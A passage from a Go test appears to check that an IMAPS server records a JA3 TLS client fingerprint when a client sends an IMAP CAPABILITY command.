	imapsConn := dialTestTLS(t, imapsPort)
	imapsReader := bufio.NewReader(imapsConn)
	_, _ = imapsReader.ReadString('\n')
	_, _ = io.WriteString(imapsConn, "A1 CAPABILITY\r\n")
	_, _ = imapsReader.ReadString('\n')
	imapEv := waitType(t, imapsEvents, "imap.command")
	rawJSON, _ := json.Marshal(imapEv.Payload["client_fp"])
	if !strings.Contains(string(rawJSON), `"kind":"ja3"`) {
		t.Fatalf("IMAPS event missing JA3 client_fp: %#v", imapEv.Payload)
	}
}
